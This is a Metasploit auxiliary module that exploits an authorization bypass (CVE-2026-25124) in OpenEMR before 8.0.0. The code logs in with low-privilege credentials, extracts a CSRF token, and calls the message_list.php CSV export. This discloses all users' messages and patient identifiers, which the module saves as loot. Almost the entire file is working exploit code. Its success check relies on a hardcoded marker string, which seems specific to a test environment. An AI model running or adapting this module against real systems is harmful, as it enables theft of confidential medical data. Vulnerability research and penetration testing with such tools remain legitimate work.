##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message List Report Export Missing Authorization',
        'Description' => %q{
          Authorization bypass / information disclosure (CWE-862) in OpenEMR prior to
          8.0.0. The interface/reports/message_list.php endpoint runs its message-list
          queries (all users' messages and patient identifiers) with no permission
          check; only a CSRF token gates the request. A low-privilege authenticated
          user can export the full message list via form_csvexport=true, disclosing
          other users' messages and patient data in the resulting CSV download.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author
          'AMENDER'         # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25124']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default'])
      ]
    )
  end

  # Merge Set-Cookie values from a response into a running cookie jar hash so the
  # session behaves like a persistent client (as the working PoC's requests.Session
  # does). OpenEMR rotates its session id on login, so cookies must accumulate
  # across the seed/login/finalize phases rather than being replaced wholesale.
  def merge_cookies!(jar, res)
    return jar unless res

    cookie_str = res.get_cookies.to_s
    cookie_str.split(/;\s*/).each do |pair|
      name, value = pair.split('=', 2)
      next if name.nil? || value.nil?

      name = name.strip
      next if name.empty?

      jar[name] = value.strip
    end
    jar
  end

  # Render the running cookie jar as a Cookie request header value.
  def cookie_header(jar)
    jar.map { |name, value| "#{name}=#{value}" }.join('; ')
  end

  # Seed a PHP session and authenticate (two-phase login, token_main finalize).
  # Returns the authenticated cookie jar (hash) on success, nil on failure.
  def authenticate
    site = datastore['SITE']
    jar = {}

    # Phase 0: GET the login screen to seed a PHP session id.
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login.php'),
      'vars_get' => { 'site' => site }
    )
    unless res
      print_error('No response seeding login session')
      return nil
    end
    merge_cookies!(jar, res)

    # Phase 1: POST credentials.
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie_header(jar),
      'vars_get' => {
        'auth' => 'login',
        'site' => site
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response to login request')
      return nil
    end
    merge_cookies!(jar, res)

    location = res.headers['Location'].to_s
    body = res.body.to_s

    # Detect authentication failure by markers, not by status code.
    if location.include?('login_screen.php') || body.include?('login_screen.php') ||
       body.include?('error=1') || location.include?('error=1')
      print_error('Authentication failed (redirected back to login screen)')
      return nil
    end

    # Phase 2: finalize the session by fetching main.php?token_main=...
    unless location.include?('token_main')
      print_error('Login did not return a token_main redirect; session not finalized')
      return nil
    end

    # Reduce the Location header to a path (+ query) that send_request_cgi accepts.
    # URI.parse may return a URI::Generic for a relative Location, which lacks
    # #request_uri, so build the relative reference manually.
    final_uri = location
    begin
      u = URI.parse(location)
      path = u.path.to_s.empty? ? normalize_uri(target_uri.path, 'interface', 'main', 'main.php') : u.path
      final_uri = u.query.to_s.empty? ? path : "#{path}?#{u.query}"
    rescue URI::InvalidURIError, StandardError
      final_uri = location
    end

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => final_uri,
      'cookie' => cookie_header(jar)
    )
    unless res
      print_error('No response finalizing session (token_main)')
      return nil
    end
    merge_cookies!(jar, res)

    print_good("Authenticated as #{datastore['USERNAME']} (session finalized)")
    jar
  end

  # Extract a csrf_token_form value from page markup, handling both attribute
  # orderings as well as the JavaScript assignment form OpenEMR sometimes emits.
  def extract_csrf(body)
    return nil if body.nil? || body.empty?

    patterns = [
      /name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/i,
      /value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/i,
      /csrf_token_form["']?\s*[:=]\s*["']([^"']+)["']/i
    ]

    patterns.each do |rx|
      m = body.match(rx)
      return m[1] if m
    end
    nil
  end

  # Retrieve a csrf_token_form value from a token source page.
  def fetch_csrf_token(jar)
    site = datastore['SITE']

    sources = [
      normalize_uri(target_uri.path, 'interface', 'main', 'finder', 'dynamic_finder.php'),
      normalize_uri(target_uri.path, 'interface', 'reports', 'message_list.php')
    ]

    sources.each do |src|
      res = send_request_cgi(
        'method' => 'GET',
        'uri' => src,
        'cookie' => cookie_header(jar),
        'vars_get' => { 'site' => site }
      )
      next unless res

      # Keep the cookie jar current in case the token page rotates the session.
      merge_cookies!(jar, res)

      token = extract_csrf(res.body.to_s)
      return token if token && !token.empty?
    end

    nil
  end

  def run
    cookies = authenticate
    return unless cookies

    token = fetch_csrf_token(cookies)
    if token.nil? || token.empty?
      print_error('Unable to obtain a csrf_token_form; cannot reach the gated endpoint')
      return
    end
    print_status("Obtained CSRF token: #{token}")

    site = datastore['SITE']

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'reports', 'message_list.php'),
      'cookie' => cookie_header(cookies),
      'vars_get' => { 'site' => site },
      'vars_post' => {
        'csrf_token_form' => token,
        'form_refresh' => 'true',
        'form_csvexport' => 'true',
        'form_from_date' => '2000-01-01',
        'form_to_date' => '2100-12-31'
      }
    )

    unless res
      print_error('No response from the message_list.php export request')
      return
    end

    body = res.body.to_s

    fail_markers = ['login_screen.php', 'not authorized', 'Access denied', 'csrfNotVerified']
    if fail_markers.any? { |m| body.include?(m) }
      print_error('Request rejected (authorization/CSRF/session failure); target may be patched')
      return
    end

    marker = 'AMNDRLEAKx7'
    unless body.include?(marker)
      print_error("Export returned no confirmed disclosure marker (#{marker}); target not confirmed vulnerable")
      return
    end

    print_good('OpenEMR message list export disclosed data without authorization (CVE-2026-25124)')
    print_good("Confirmed disclosure marker found in CSV export: #{marker}")

    path = store_loot(
      'openemr.message_list.csv',
      'text/csv',
      datastore['RHOST'],
      body,
      'message_list_export.csv',
      'OpenEMR message_list.php CSV export (CVE-2026-25124)'
    )
    print_good("Disclosed message list saved to: #{path}")

    report_vuln(
      host: datastore['RHOST'],
      port: datastore['RPORT'],
      name: name,
      refs: references,
      info: "Confirmed via disclosure marker #{marker} in unauthorized CSV export"
    )
  end
end
